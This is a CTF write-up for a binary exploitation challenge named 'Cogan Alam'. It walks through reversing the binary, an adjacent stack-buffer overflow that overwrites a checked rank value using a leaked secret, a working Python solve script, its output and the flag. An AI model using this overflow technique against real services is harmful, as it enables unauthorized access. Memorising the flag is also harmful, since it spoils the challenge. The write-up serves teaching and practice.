# Cogan Alam — Writeup

- **Category:** Binary Exploitation
- **Points:** 100
- **File:** `cogan_alam` (ELF64, dynamically linked)

## Description

> Cogan Alam didukung di hadapan pemerintah dalam perarakan dan sesiapa yang
> mendukungnya berjalan dengan darjat yang dikurniakan kepadanya. Balai hanya
> mencatat nama pendukung dalam daftar perarakan. Derajat itu urusan balai,
> bukan urusan yang mencatat. Cuma, dalam daftar itu, darjat duduk terlalu
> hampir dengan nama.

The description is the whole hint: the balai (server) records the *nama*
(name/supporter string) and manages the *darjat* (rank) itself — but in the
list they "sit too close together". Classic adjacent-buffer overflow.

## Recon

```sh
$ file cogan_alam
cogan_alam: ELF 64-bit LSB executable, x86-64, ... not stripped

$ readelf -h cogan_alam | grep Type
  Type: EXEC (Executable file)          # no PIE
$ readelf -l cogan_alam | grep -A1 STACK
  GNU_STACK ...  RW  0x10                 # NX enabled
```

Stack canary is present (`__stack_chk_fail` in the PLT and an `fs:0x28`
prologue/epilogue), NX is on, no PIE. Only one interesting function — `main`.

## Reversing `main`

```
open("/dev/urandom", O_RDONLY)             → fd
read(fd, &rand4, 4)                        → *(int*)(rsp+0x0c) = 4 random bytes
if (rand4 == 0) rand4 = 0x53414841;        // "AHAS" fallback
ebx = rand4;                               // the "darjat"

puts("=== Perarakan Cogan ===");
puts("Cogan didukung hanya oleh mereka yang berdarjat pada hari ini.");
printf("Tera perarakan hari ini: 0x%08x\n", ebx);      // <-- leak
puts("Hanya nama pendukung dicatat dalam daftar perarakan.");
fwrite("Nama pendukung: ", 1, 0x10, stdout);

char buf[64];                              // rsp+0x10
int  darjat = 0;                           // rsp+0x50
read(0, buf, 0x48);                        // 72 bytes into a 64-byte buffer
buf[0x3f] = 0;                             // null-terminate at byte 63

printf("Salam, %s\n", buf);
printf("Darjat tercatat: 0x%08x\n", darjat);

if (darjat == ebx) {
    fd = open("/home/cogan/panji.txt", O_RDONLY);
    read(fd, flagbuf, 0x7f);
    printf("[*] Cogan didukung. Daulat: %s", flagbuf);
} else {
    puts("[-] Darjat tidak sepadan dengan tera hari ini.");
}
```

Two things stand out:

1. `Tera perarakan hari ini: 0x%08x` **prints the random darjat back to us
   before the read.** No leak needed — the server hands it over.
2. `read(0, buf, 0x48)` writes 72 bytes into a 64-byte buffer. `darjat` lives
   at `rsp+0x50`, exactly `0x40` bytes after `buf` at `rsp+0x10`. Bytes 64–67
   of our input land directly on `darjat`. The forced null at `buf[0x3f]`
   only touches offset 63, so the overflow is clean.

## Vulnerability

Adjacent-buffer overflow of `darjat` via `read`, combined with an information
disclosure of the same secret the check compares against. There is no need to
smash the return address — the canary and NX are irrelevant.

Layout on the stack (bytes from `rsp`):

```
0x10 ┌────────────────────────────┐
     │ buf[64]  (nama pendukung)  │  ← read() writes here
0x50 ├────────────────────────────┤
     │ darjat (int32)             │  ← check compares this to ebx
0x54 ├────────────────────────────┤
      ...
```

## Exploit

1. Read the banner until the `Nama pendukung:` prompt.
2. Grep `Tera perarakan hari ini: 0x????????` out of the banner.
3. Send `b"A"*64 + p32(tera)` and read the response.

```python
#!/usr/bin/env python3
import re, sys, socket, struct

def solve(host, port):
    s = socket.socket()
    s.connect((host, int(port)))
    s.settimeout(10)

    data = b""
    while b"Nama pendukung:" not in data:
        chunk = s.recv(4096)
        if not chunk: break
        data += chunk
        sys.stdout.write(chunk.decode(errors="replace")); sys.stdout.flush()

    tera = int(re.search(rb"Tera perarakan hari ini:\s*0x([0-9a-fA-F]{8})",
                         data).group(1), 16)
    print(f"\n[+] Leaked tera = 0x{tera:08x}")

    s.sendall(b"A" * 64 + struct.pack("<I", tera) + b"\n")

    while True:
        try: chunk = s.recv(4096)
        except socket.timeout: break
        if not chunk: break
        sys.stdout.write(chunk.decode(errors="replace")); sys.stdout.flush()

if __name__ == "__main__":
    solve(sys.argv[1], sys.argv[2])
```

```
$ python3 solve.py 168.144.106.166 30001
=== Perarakan Cogan ===
Cogan didukung hanya oleh mereka yang berdarjat pada hari ini.
Tera perarakan hari ini: 0x4faf4468
Hanya nama pendukung dicatat dalam daftar perarakan.
Nama pendukung:
[+] Leaked tera = 0x4faf4468
Salam, AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
Darjat tercatat: 0x4faf4468
[*] Cogan didukung. Daulat: 3108{c0g4n_4l4m_d1dukung_d4rj4t_d1r3but}
```

## Flag

```
3108{c0g4n_4l4m_d1dukung_d4rj4t_d1r3but}
```

The flag ("darjat direbut" = *the rank has been seized*) confirms the intended
path: the darjat was ours to overwrite.

## Takeaways

- Always audit every `printf`/`puts` for values the program has "casually"
  disclosed. A 32-bit secret compared against user input, printed once, is a
  free win — no need to look for a format-string bug or a leak primitive.
- `read(fd, buf, n)` with `n > sizeof(buf)` is dangerous even when the
  overflow is only a few bytes. The next stack slot is often the exact thing
  the check is guarding.
- A post-read `buf[k] = 0` "sanitiser" only nulls a single byte. If `k` is
  inside the buffer, it doesn't stop the overflow — it just splits the input
  into a printable string and a raw tail.
